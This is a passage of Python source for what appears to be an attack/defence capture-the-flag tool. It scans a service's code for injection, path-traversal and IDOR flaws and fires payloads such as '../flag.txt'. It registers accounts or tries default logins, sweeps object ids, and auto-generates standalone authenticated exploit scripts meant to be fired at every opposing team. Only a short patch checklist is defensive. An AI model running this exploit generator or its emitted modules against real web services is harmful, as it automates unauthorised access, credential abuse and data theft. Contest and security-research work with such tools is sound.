        if auto and not creds:
            creds = _random_creds()
        if auto and reg:
            route_r, uf_r, pf_r = reg
            st, txt = post_form(host, port, route_r, [uf_r, pf_r], list(creds))
            if verbose:
                print(f"  ! registered {creds[0]} at {route_r} -> {st or 'no response'}")
        if lg:
            route, uf, pf = lg
            cookie = login(host, port, route, uf, pf, creds)
            if not cookie:
                cookie, dcred = login_with_defaults(host, port, lg, verbose)
                if dcred:
                    creds = dcred
            login_info = {"path": route, "user_field": uf, "pass_field": pf,
                          "creds": creds,
                          "register": reg[0] if (auto and reg) else None,
                          "register_fields": (reg[1], reg[2]) if (auto and reg) else None}
            if verbose:
                print(f"  ! session: POST {route} as {creds[0]} -> "
                      f"{'cookie acquired' if cookie else 'no Set-Cookie (service may not need auth)'}")
    texts = []
    for path in source_files(root):
        try:
            texts.append(open(path, encoding="utf-8", errors="replace").read())
        except Exception:
            continue
    flows_tried = set()
    for f in scan(root):
        if f["class"] == "mem":
            continue
        fl_ = build_flow(f, texts)
        if fl_:
            flags = [x for x in f["flag_paths"] if "flag" in x.lower()] or ["flag.txt"]
            up = flags[0].lstrip("./")
            cand = ["../" + up, up, "/" + up]
            for pv in cand:
                try:
                    import flow as _flow
                    import flow as _flowlib
                    if fl_.get("nonce"):
                        _flowlib.__dict__.setdefault("_seed", True)
                    resp, vv, flagv = _flowlib.run(host, port, fl_, payload=pv,
                                                   extra={"nonce": fl_.get("nonce", "")}
                                                   if fl_.get("nonce") else None)
                except Exception:
                    resp, flagv = "", None
                if verbose:
                    print(f"  > flow {fl_['kind']}: {len(fl_['steps'])} step(s), payload {pv!r}"
                          f" -> {'FLAG' if flagv else 'no flag'}")
                if flagv:
                    hits.append({"finding": f, "label": f"flow {fl_['kind']}", "request": "",
                                 "method": "FLOW", "body": None, "headers": [],
                                 "flag": flagv, "login": login_info, "flow": fl_,
                                 "payload": pv, "port": port})
                    break
        for pl in payloads(f):
            label = pl["label"]; path = pl["path"]
            body = _http(host, port, path, cookie=cookie, method=pl["method"],
                         body=pl["body"], headers=pl["headers"])
            if not body:
                continue
            if f["class"] == "ssti" and "49" in body and label == "ssti detect":
                if verbose:
                    print(f"  ! template injection CONFIRMED at {f['route']} ({f['param']})")
            m = FLAG_RE.search(body)
            if m:
                if verbose:
                    print(f"  ✓ FLAG via {label}  {f['route']}?{f['param']}  ({f['file']}:{f['line']})")
                hits.append({"finding": f, "label": label, "request": path,
                             "method": pl["method"], "body": pl["body"],
                             "headers": pl["headers"],
                             "flag": m.group(0), "login": login_info})
                break
    # two sinks on the same line pair produce the same request — emit one module, not two
    uniq, seen = [], set()
    for h in hits:
        if h["request"] in seen:
            continue
        seen.add(h["request"]); uniq.append(h)
    return uniq


# ── authz / IDOR ────────────────────────────────────────────────────────────
ID_PH = re.compile(r"<(?:int:)?\w+>|:\w+|\{\w+\}|%s")


def id_routes(text):
    """Routes that take an object id — the shape every IDOR needs. Covers framework
    placeholders (`<int:id>`, `:id`) and the stdlib idiom where the handler takes a path
    prefix and parses the tail itself (`startswith("/note/")` + `split("/")[-1]`)."""
    out = []
    for pos, route in _routes(text):
        if ID_PH.search(route):
            out.append(route)
            continue
        s_, e_ = _func_span(text, pos)
        body = text[s_:e_]
        if route.endswith("/") and ('.split("/")' in body or "rsplit" in body or "int(" in body):
            out.append(route + "{id}")
    return out


def id_url(route, i):
    return ID_PH.sub(str(i), route, count=1)


def idor(root, host, port, creds=None, auto=False, max_id=30, verbose=True):
    """Authenticated id sweep. The ownership check is an ABSENCE, so there is no pattern to
    grep: you prove it by asking for an id you don't own and seeing an answer that isn't the
    'no such thing' answer."""
    texts = []
    for path in source_files(root):
        try:
            texts.append(open(path, encoding="utf-8", errors="replace").read())
        except Exception:
            continue
    cookie, login_info = None, None
    if creds or auto:
        reg = lg = None
        for txt in texts:
            rts = _routes(txt)
            reg = reg or find_register(txt, rts)
            lg = lg or find_login(txt, rts)
        if auto and not creds:
            creds = _random_creds()
        if auto and reg:
            post_form(host, port, reg[0], [reg[1], reg[2]], list(creds))
        if lg:
            cookie = login(host, port, lg[0], lg[1], lg[2], creds)
            if not cookie:
                cookie, dcred = login_with_defaults(host, port, lg, verbose)
                if dcred:
                    creds = dcred
            login_info = {"path": lg[0], "user_field": lg[1], "pass_field": lg[2],
                          "creds": creds,
                          "register": reg[0] if (auto and reg) else None,
                          "register_fields": (reg[1], reg[2]) if (auto and reg) else None}
            if verbose:
                print(f"  ! session: {creds[0]} -> {'cookie' if cookie else 'no cookie'}")

    routes = []
    for txt in texts:
        routes += id_routes(txt)
    routes = list(dict.fromkeys(routes))
    if verbose:
        print(f"  {len(routes)} id-taking route(s): {', '.join(routes[:6]) or '-'}")

    hits, cands = [], []
    for route in routes:
        missing = _http(host, port, id_url(route, 987654321), cookie=cookie)
        for i in range(0, max_id + 1):
            body = _http(host, port, id_url(route, i), cookie=cookie)
            if not body:
                continue
            m = FLAG_RE.search(body)
            if m:
                if verbose:
                    print(f"  ✓ FLAG via {id_url(route, i)}")
                if sum(1 for h in hits if h["finding"]["route"] == route) >= 3:
                    continue
                hits.append({"finding": {"class": "idor", "file": route, "line": 0,
                                         "route": route, "param": "id", "note": "no ownership check",
                                         "flag_paths": []},
                             "label": f"idor id={i}", "request": id_url(route, i),
                             "flag": m.group(0), "login": login_info})
            if body != missing and len(body) > 8:
                cands.append((route, i))
    if verbose and cands:
        print(f"  ! {len(cands)} candidate(s) returning data for an id we may not own: "
              f"{cands[:4]}")
    return hits, cands, login_info


# ── emit ────────────────────────────────────────────────────────────────────
TEMPLATE = '''#!/usr/bin/env python3
"""AUTO-GENERATED by hunt.py — {label}
found in {file}:{line}  ({note})
route {route}  param {param}

Proven against our own instance. validate.py re-proves it; the farm fires it at every enemy.
"""
import os, sys, socket, re, binascii

FLAG_RE = re.compile(os.environ.get("AD_FLAG_REGEX") or r"{regex}")
PORT = {port}
PATH = {path!r}
METHOD = {method!r}
BODY = binascii.unhexlify({body_hex!r})
HEADERS = {headers!r}


def exploit(ip):
    try:
        s = socket.create_connection((ip, PORT), timeout=4)
        s.settimeout(4)
        lines = [f"{{METHOD}} {{PATH}} HTTP/1.1", f"Host: {{ip}}:{{PORT}}"]
        lines += HEADERS
        if BODY:
            lines.append(f"Content-Length: {{len(BODY)}}")
        lines.append("Connection: close")
        s.sendall(("\\r\\n".join(lines) + "\\r\\n\\r\\n").encode() + BODY)
        buf = b""
        while len(buf) < 262144:
            d = s.recv(8192)
            if not d:
                break
            buf += d
        s.close()
        return set(FLAG_RE.findall(buf.decode("latin-1")))
    except Exception:
        return set()


if __name__ == "__main__":
    ip = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    for f in exploit(ip):
        print(f)
'''


TEMPLATE_AUTH = '''#!/usr/bin/env python3
"""AUTO-GENERATED by hunt.py (AUTHENTICATED) — __LABEL__
found in __FILE__:__LINE__  (__NOTE__)
route __ROUTE__  param __PARAM__   session via POST __LOGIN_PATH__

The bug is behind a login. This module authenticates on every run and carries the cookie.
"""
import os, sys, socket, re, binascii

FLAG_RE = re.compile(os.environ.get("AD_FLAG_REGEX") or r"__REGEX__")
PORT = __PORT__
PATH = __PATH__
METHOD = __METHOD__
BODY = binascii.unhexlify(__BODY__)
HEADERS = __HEADERS__
LOGIN_PATH = __LOGIN_PATH__
LOGIN_FIELDS = __FIELDS__
REGISTER_PATH = __REGISTER_PATH__
REGISTER_FIELDS = __REGISTER_FIELDS__
CREDS = __CREDS__


def _req(ip, raw):
    s = socket.create_connection((ip, PORT), timeout=4)
    s.settimeout(4)
    s.sendall(raw)
    buf = b""
    while len(buf) < 262144:
        try:
            d = s.recv(8192)
        except socket.timeout:
            break
        if not d:
            break
        buf += d
    s.close()
    return buf


def _post(ip, path, body):
    raw = (f"POST {path} HTTP/1.1\\r\\nHost: {ip}:{PORT}\\r\\n"
           f"Content-Type: application/x-www-form-urlencoded\\r\\n"
           f"Content-Length: {len(body)}\\r\\nConnection: close\\r\\n\\r\\n{body}").encode()
    return _req(ip, raw).decode("latin-1")


def _cookie(ip):
    import secrets
    u, p = CREDS if CREDS else ("hx" + secrets.token_hex(4), "Px" + secrets.token_hex(6))
    if REGISTER_PATH:
        _post(ip, REGISTER_PATH, f"{REGISTER_FIELDS[0]}={u}&{REGISTER_FIELDS[1]}={p}")
    resp = _post(ip, LOGIN_PATH, f"{LOGIN_FIELDS[0]}={u}&{LOGIN_FIELDS[1]}={p}")
    for line in resp.split("\\r\\n"):
        if line.lower().startswith("set-cookie:"):
            return line.split(":", 1)[1].strip().split(";")[0]
    return None


def exploit(ip):
    c = _cookie(ip)
    lines = [f"{METHOD} {PATH} HTTP/1.1", f"Host: {ip}:{PORT}"]
    lines += HEADERS
    if c:
        lines.append("Cookie: " + c)
    if BODY:
        lines.append(f"Content-Length: {len(BODY)}")
    lines.append("Connection: close")
    raw = ("\\r\\n".join(lines) + "\\r\\n\\r\\n").encode() + BODY
    return set(FLAG_RE.findall(_req(ip, raw).decode("latin-1")))


if __name__ == "__main__":
    ip = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    for f in exploit(ip):
        print(f)
'''


def emit(hits, root, outdir):
    written = []
    os.makedirs(outdir, exist_ok=True)      # `--out newdir` used to crash on the first write
    for i, h in enumerate(hits, 1):
        f = h["finding"]
        name = f"auto_{os.path.basename(root).replace('-', '_')}_{f['class']}{i if i > 1 else ''}.py"
        name = re.sub(r"[^\w.]", "_", name)
        if h.get("flow"):
            import flow as _flowlib
            body = _flowlib.render(h["flow"], h["label"], f["file"], f["line"], f["note"],
                                   h.get("port", 80), FLAG_RE.pattern)
            body = body.replace('payload="{payload}"', 'payload=' + repr(h.get("payload", "")))
            dest = os.path.join(outdir, name)
            os.makedirs(outdir, exist_ok=True)
            with open(dest, "w") as fh:
                fh.write(body)
            os.chmod(dest, 0o755)
            written.append(dest)
            continue
        if h.get("login"):
            lg = h["login"]
            body = (TEMPLATE_AUTH
                    .replace("__LABEL__", h["label"])
                    .replace("__FILE__", f["file"])
                    .replace("__LINE__", str(f["line"]))
                    .replace("__NOTE__", f["note"])
                    .replace("__ROUTE__", f["route"])
                    .replace("__PARAM__", str(f["param"]))
                    .replace("__LOGIN_PATH__", repr(lg["path"]))
                    .replace("__CREDS__", repr(tuple((h.get("login") or {}).get("creds")
                                                     or h["creds"]))
                             if ((h.get("login") or {}).get("creds") or h.get("creds"))
                             else "None")
                    .replace("__METHOD__", repr(h.get("method", "GET")))
                    .replace("__BODY__", repr((h.get("body") or b"").hex()))
                    .replace("__HEADERS__", repr(h.get("headers") or []))
                    .replace("__REGISTER_PATH__", repr((h.get("login") or {}).get("register")))
                    .replace("__REGISTER_FIELDS__",
                             repr((h.get("login") or {}).get("register_fields")
                                  or ("username", "password")))
                    .replace("__FIELDS__", repr((lg["user_field"], lg["pass_field"])))
                    .replace("__REGEX__", FLAG_RE.pattern)
                    .replace("__PORT__", str(h.get("port", 80)))
                    .replace("__PATH__", repr(h["request"])))
        else:
            body = TEMPLATE.format(label=h["label"], file=f["file"], line=f["line"], note=f["note"],
                                   route=f["route"], param=f["param"], regex=FLAG_RE.pattern,
                                   port=h.get("port", 80), path=h["request"],
                                   method=h.get("method", "GET"),
                                   body_hex=(h.get("body") or b"").hex(),
                                   headers=h.get("headers") or [])
        dest = os.path.join(outdir, name)
        with open(dest, "w") as fh:
            fh.write(body)
        os.chmod(dest, 0o755)
        written.append(dest)
    return written


# ── patch checklist ─────────────────────────────────────────────────────────
FIX = {
    "traversal": "resolve the path and refuse anything outside the intended directory "
                 "(os.path.realpath + startswith check), or whitelist basenames",
    "ssti": "never render a user string as a template; pass it as a variable "
            "(render_template(..., name=user_input))",
    "cmdi": "drop the shell: subprocess.run([...], shell=False) with an argv list, or "
            "validate the argument against a strict allow-list",
    "sqli": "parameterise the query (cursor.execute('... WHERE id=?', (x,)))",
    "deser": "never unpickle/unserialize request data; use JSON",
    "mem": "replace with a bounded copy (strncpy/snprintf) or a length-checked read",
}


def patch_plan(root):
    fs = scan(root)
    if not fs:
        print("no findings — either the code is clean or it is minified/compiled.")
        return 1
    print(f"{len(fs)} finding(s) in {root}\n")
    seen = set()
    for f in fs:
        key = (f["file"], f["line"], f["class"])
        if key in seen:
            continue
        seen.add(key)
        print(f"[{f['class']:9}] {f['file']}:{f['line']}  {f['sink']}")
        print(f"            route {f['route']}  param {f['param']}")
        print(f"            FIX: {FIX.get(f['class'], 'review')}")
    print("\nAfter EVERY patch: restart the service and run the checker-equivalent probe "
          "(sentinel.py probe). A patch that breaks the program costs SLA every tick — it is "
          "worse than the bug.")
    return 0


# ── main ────────────────────────────────────────────────────────────────────
def _split_at(at, default_port):
    if not at:
        return "127.0.0.1", default_port
    if ":" in at:
        h, p = at.rsplit(":", 1)
        return h, int(p)
    return at, default_port


def main():
    ap = argparse.ArgumentParser(description="source -> working exploit for an A/D service")
    ap.add_argument("cmd", choices=["scan", "probe", "auto", "patch", "idor"])
    ap.add_argument("path")
    ap.add_argument("--at", default="", help="host:port of YOUR instance")
    ap.add_argument("--out", default=os.path.join(DIR, "exploits"))
    ap.add_argument("--ids", type=int, default=30, help="highest object id to sweep (idor)")
    ap.add_argument("--auth", default="", help="user:pass, or 'auto' to register a fresh account first. "
                                              "Most A/D bugs are behind a session.")
    a = ap.parse_args()

    if a.cmd == "scan":
        fs = scan(a.path)
        if not fs:
            print("no findings.")
            return 1
        print(f"{'CLASS':10} {'FILE:LINE':28} {'ROUTE':18} PARAM")
        for f in fs:
            print(f"{f['class']:10} {(f['file'] + ':' + str(f['line'])):28} "
                  f"{f['route']:18} {f['param']}")
        print(f"\n{len(fs)} finding(s). Next: hunt.py probe {a.path} --at 127.0.0.1:<port>")
        return 0

    if a.cmd == "patch":
        return patch_plan(a.path)

    if a.cmd == "idor":
        host, port = _split_at(a.at, 80)
        auto = (a.auth or "").strip().lower() == "auto"
        creds = None if auto or not a.auth else tuple(a.auth.split(":", 1))
        print(f"[hunt] idor sweep {host}:{port} ids 0..{a.ids}"
              + ("  (auto-register)" if auto else ""))
        hits, cands, info = idor(a.path, host, port, creds=creds, auto=auto, max_id=a.ids)
        if not hits:
            print("[hunt] no flag from the id sweep." +
                  (" Candidates above are worth a manual look." if cands else ""))
            return 1
        for h in hits:
            h["port"] = port
            h["creds"] = creds
        for w in emit(hits, a.path, a.out):
            print(f"[hunt] wrote {os.path.relpath(w, DIR)}")
        print("[hunt] prove it: validate")
        return 0

    host, port = _split_at(a.at, 80)
    auto = (a.auth or "").strip().lower() == "auto"
    creds = None if auto or not a.auth else tuple(a.auth.split(":", 1))
    print(f"[hunt] probing {host}:{port} against {a.path}"
          + (f"  (authenticated as {creds[0]})" if creds else
             ("  (auto-registering a fresh account)" if auto else "")))
    hits = probe(a.path, host, port, creds=creds, auto=auto)
    if not hits:
        print("[hunt] no flag pulled. Static findings above are still your map — read the "
              "flagged lines; the payload needs adjusting by hand.")
        return 1
    for h in hits:
        h["port"] = port
        h["creds"] = creds          # None = auto-register a fresh account per run
    if a.cmd == "probe":
        for h in hits:
            print(f"  {h['label']}  ->  {h['request']}")
        return 0
    written = emit(hits, a.path, a.out)
    for w in written:
        print(f"[hunt] wrote {os.path.relpath(w, DIR)}")
    print(f"\n[hunt] {len(written)} module(s). Prove them: python3 validate.py")
    return 0


if __name__ == "__main__":
    sys.exit(main())
